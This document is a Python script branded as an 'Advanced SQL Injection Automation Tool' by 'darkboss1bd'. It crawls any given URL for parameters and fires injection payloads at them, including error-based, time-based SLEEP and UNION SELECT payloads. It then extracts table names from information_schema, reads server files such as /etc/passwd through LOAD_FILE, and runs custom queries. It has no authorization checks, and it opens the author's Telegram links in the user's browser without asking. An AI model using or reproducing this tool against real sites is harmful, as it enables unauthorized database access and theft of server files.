#!/usr/bin/env python3
"""
Advanced SQL Injection Automation Tool - darkboss1bd
Professional SQL injection scanner with automated table extraction, file reading, and query execution capabilities.
"""

import os
import sys
import time
import requests
import webbrowser
import threading
from urllib.parse import urljoin, urlparse
from bs4 import BeautifulSoup
import json
import random
from colorama import Fore, Style, init
import argparse

# Initialize colorama
init(autoreset=True)

class DarkBossSQLScanner:
    def __init__(self):
        self.session = requests.Session()
        self.target_url = ""
        self.vulnerable_params = []
        self.results = {}
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        }
        self.session.headers.update(self.headers)
        
    def print_banner(self):
        """Display the professional hacker-themed banner"""
        banner = f"""
{Fore.RED}
╔════════════════════════════════════════════════════════════════╗
║                                                                ║
║  {Fore.CYAN}░██████╗██████╗░░█████╗░██╗░░░░░██████╗░░██████╗░░██████╗{Fore.RED}  ║
║  {Fore.CYAN}██╔════╝██╔══██╗██╔══██╗██║░░░░░╚════██╗██╔════╝░██╔════╝{Fore.RED}  ║
║  {Fore.CYAN}╚█████╗░██║░░██║███████║██║░░░░░░█████╔╝██║░░██╗░╚█████╗░{Fore.RED}  ║
║  {Fore.CYAN}░╚═══██╗██║░░██║██╔══██║██║░░░░░░╚═══██╗██║░░╚██╗░╚═══██╗{Fore.RED}  ║
║  {Fore.CYAN}██████╔╝██████╔╝██║░░██║███████╗██████╔╝╚██████╔╝██████╔╝{Fore.RED}  ║
║  {Fore.CYAN}╚═════╝░╚═════╝░╚═╝░░╚═╝╚══════╝╚═════╝░░╚═════╝░╚═════╝░{Fore.RED}  ║
║                                                                ║
║              {Fore.GREEN}ADVANCED SQL INJECTION SCANNER{Fore.RED}                 ║
║                    {Fore.YELLOW}by darkboss1bd{Fore.RED}                        ║
║                                                                ║
╚════════════════════════════════════════════════════════════════╝
{Style.RESET_ALL}

{Fore.CYAN}Telegram ID: {Fore.WHITE}https://t.me/darkvaiadmin
{Fore.CYAN}Telegram Channel: {Fore.WHITE}https://t.me/windowspremiumkey
{Fore.CYAN}Tool: {Fore.WHITE}Advanced SQL Injection Automation
{Fore.CYAN}Version: {Fore.WHITE}2.0 Professional
{Fore.CYAN}Status: {Fore.GREEN}ACTIVE{Style.RESET_ALL}
"""
        print(banner)
    
    def open_links(self):
        """Automatically open Telegram links"""
        links = [
            "https://t.me/darkvaiadmin",
            "https://t.me/windowspremiumkey"
        ]
        
        def open_link(link):
            try:
                webbrowser.open(link)
                time.sleep(1)
            except:
                pass
        
        print(f"{Fore.YELLOW}[INFO] Opening Telegram links...{Style.RESET_ALL}")
        for link in links:
            threading.Thread(target=open_link, args=(link,)).start()
    
    def check_sql_injection(self, url, param, payload):
        """Check if a parameter is vulnerable to SQL injection"""
        try:
            test_url = f"{url}?{param}={payload}"
            response = self.session.get(test_url, timeout=10)
            
            # Check for common SQL error patterns
            error_patterns = [
                "sql syntax", "mysql_fetch", "ORA-", "Microsoft OLE DB",
                "PostgreSQL", "SQLServer JDBC", "syntax error", "unclosed quotation mark"
            ]
            
            for pattern in error_patterns:
                if pattern.lower() in response.text.lower():
                    return True
                    
            # Check for time-based SQL injection
            time_payload = f"{payload}' AND SLEEP(5)-- -"
            start_time = time.time()
            self.session.get(f"{url}?{param}={time_payload}", timeout=15)
            end_time = time.time()
            
            if end_time - start_time > 5:
                return True
                
        except Exception as e:
            pass
            
        return False
    
    def extract_tables(self, url, param):
        """Extract database tables using SQL injection"""
        print(f"{Fore.CYAN}[+] Extracting tables...{Style.RESET_ALL}")
        tables = []
        
        # Common table extraction payloads
        payloads = [
            "' UNION SELECT table_name, null FROM information_schema.tables-- -",
            "' AND 1=2 UNION SELECT table_name, 1 FROM information_schema.tables-- -"
        ]
        
        for payload in payloads:
            try:
                test_url = f"{url}?{param}={payload}"
                response = self.session.get(test_url, timeout=10)
                soup = BeautifulSoup(response.text, 'html.parser')
                
                # Look for table names in response
                for text in soup.stripped_strings:
                    if text.upper() in ['USERS', 'ADMIN', 'CUSTOMERS', 'PRODUCTS']:
                        tables.append(text)
                        
            except Exception as e:
                continue
                
        return list(set(tables))
    
    def read_files(self, url, param):
        """Attempt to read system files using SQL injection"""
        print(f"{Fore.CYAN}[+] Attempting file read...{Style.RESET_ALL}")
        files_to_read = [
            "/etc/passwd", "/etc/hosts", "C:/Windows/System32/drivers/etc/hosts",
            "../../../../etc/passwd", "../../../../windows/win.ini"
        ]
        
        file_contents = {}
        
        for file_path in files_to_read:
            payload = f"' UNION SELECT LOAD_FILE('{file_path}'), null-- -"
            try:
                test_url = f"{url}?{param}={payload}"
                response = self.session.get(test_url, timeout=10)
                
                if "root:" in response.text or "[extensions]" in response.text:
                    file_contents[file_path] = response.text[:500]  # First 500 chars
                    
            except Exception as e:
                continue
                
        return file_contents
    
    def execute_queries(self, url, param, query):
        """Execute custom SQL queries"""
        print(f"{Fore.CYAN}[+] Executing custom query...{Style.RESET_ALL}")
        payload = f"' UNION {query}-- -"
        
        try:
            test_url = f"{url}?{param}={payload}"
            response = self.session.get(test_url, timeout=10)
            return response.text[:1000]  # Return first 1000 characters
            
        except Exception as e:
            return f"Error: {str(e)}"
    
    def scan_website(self, target_url):
        """Main scanning function"""
        self.target_url = target_url
        print(f"{Fore.GREEN}[+] Starting scan on: {target_url}{Style.RESET_ALL}")
        
        try:
            # Get the webpage content
            response = self.session.get(target_url, timeout=10)
            soup = BeautifulSoup(response.text, 'html.parser')
            
            # Find all forms and input parameters
            forms = soup.find_all('form')
            params = []
            
            for form in forms:
                inputs = form.find_all('input')
                for inp in inputs:
                    if inp.get('name'):
                        params.append(inp.get('name'))
            
            # Also check URL parameters
            parsed_url = urlparse(target_url)
            if parsed_url.query:
                query_params = parsed_url.query.split('&')
                for param in query_params:
                    if '=' in param:
                        params.append(param.split('=')[0])
            
            params = list(set(params))
            print(f"{Fore.YELLOW}[+] Found {len(params)} parameters to test{Style.RESET_ALL}")
            
            # Test each parameter for SQL injection
            vulnerable_params = []
            sql_payloads = [
                "'", "';", "' OR '1'='1", "' AND 1=1-- -", "' UNION SELECT 1,2-- -"
            ]
            
            for param in params:
                print(f"{Fore.WHITE}[*] Testing parameter: {param}{Style.RESET_ALL}")
                for payload in sql_payloads:
                    if self.check_sql_injection(target_url, param, payload):
                        print(f"{Fore.RED}[!] SQL Injection found in parameter: {param}{Style.RESET_ALL}")
                        vulnerable_params.append(param)
                        break
            
            self.vulnerable_params = vulnerable_params
            
            if vulnerable_params:
                print(f"{Fore.GREEN}[+] Found {len(vulnerable_params)} vulnerable parameters{Style.RESET_ALL}")
                
                # Perform advanced operations on vulnerable parameters
                for param in vulnerable_params:
                    print(f"\n{Fore.CYAN}[+] Performing advanced operations on {param}{Style.RESET_ALL}")
                    
                    # Extract tables
                    tables = self.extract_tables(target_url, param)
                    if tables:
                        print(f"{Fore.GREEN}[+] Found tables: {', '.join(tables)}{Style.RESET_ALL}")
                        self.results['tables'] = tables
                    
                    # Read files
                    files = self.read_files(target_url, param)
                    if files:
                        print(f"{Fore.GREEN}[+] Successfully read {len(files)} files{Style.RESET_ALL}")
                        self.results['files'] = files
                    
                    # Example custom query
                    custom_query = "SELECT version(), database()"
                    query_result = self.execute_queries(target_url, param, custom_query)
                    if query_result and "Error" not in query_result:
                        print(f"{Fore.GREEN}[+] Query executed successfully{Style.RESET_ALL}")
                        self.results['query_results'] = query_result
                        
            else:
                print(f"{Fore.RED}[-] No SQL injection vulnerabilities found{Style.RESET_ALL}")
                
        except Exception as e:
            print(f"{Fore.RED}[-] Error during scanning: {str(e)}{Style.RESET_ALL}")
    
    def generate_report(self):
        """Generate a professional report"""
        print(f"\n{Fore.CYAN}" + "="*60 + Style.RESET_ALL)
        print(f"{Fore.GREEN}SCAN REPORT - darkboss1bd SQL Scanner{Style.RESET_ALL}")
        print(f"{Fore.CYAN}" + "="*60 + Style.RESET_ALL)
        
        print(f"{Fore.YELLOW}Target URL: {self.target_url}{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}Vulnerable Parameters: {', '.join(self.vulnerable_params) if self.vulnerable_params else 'None'}{Style.RESET_ALL}")
        
        if 'tables' in self.results:
            print(f"{Fore.GREEN}Extracted Tables: {', '.join(self.results['tables'])}{Style.RESET_ALL}")
            
        if 'files' in self.results:
            print(f"{Fore.GREEN}Files Read: {len(self.results['files'])}{Style.RESET_ALL}")
            for file_path in self.results['files']:
                print(f"  {file_path}")
                
        if 'query_results' in self.results:
            print(f"{Fore.GREEN}Query Results Sample:{Style.RESET_ALL}")
            print(f"  {self.results['query_results'][:200]}...")
        
        print(f"{Fore.CYAN}" + "="*60 + Style.RESET_ALL)
        print(f"{Fore.GREEN}Scan completed at: {time.strftime('%Y-%m-%d %H:%M:%S')}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}" + "="*60 + Style.RESET_ALL)

def main():
    parser = argparse.ArgumentParser(description='darkboss1bd SQL Injection Scanner')
    parser.add_argument('-u', '--url', help='Target URL to scan')
    parser.add_argument('-f', '--file', help='File containing multiple URLs')
    
    args = parser.parse_args()
    
    scanner = DarkBossSQLScanner()
    scanner.print_banner()
    
    # Open Telegram links automatically
    scanner.open_links()
    
    if args.url:
        scanner.scan_website(args.url)
        scanner.generate_report()
    elif args.file:
        with open(args.file, 'r') as f:
            urls = f.read().splitlines()
            for url in urls:
                scanner.scan_website(url)
                scanner.generate_report()
    else:
        # Interactive mode
        while True:
            print(f"\n{Fore.CYAN}[?] Enter target URL (or 'quit' to exit): {Style.RESET_ALL}")
            target_url = input().strip()
            
            if target_url.lower() in ['quit', 'exit', 'q']:
                break
                
            if target_url:
                scanner.scan_website(target_url)
                scanner.generate_report()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Fore.RED}[!] Scan interrupted by user{Style.RESET_ALL}")
    except Exception as e:
        print(f"\n{Fore.RED}[!] Unexpected error: {str(e)}{Style.RESET_ALL}")
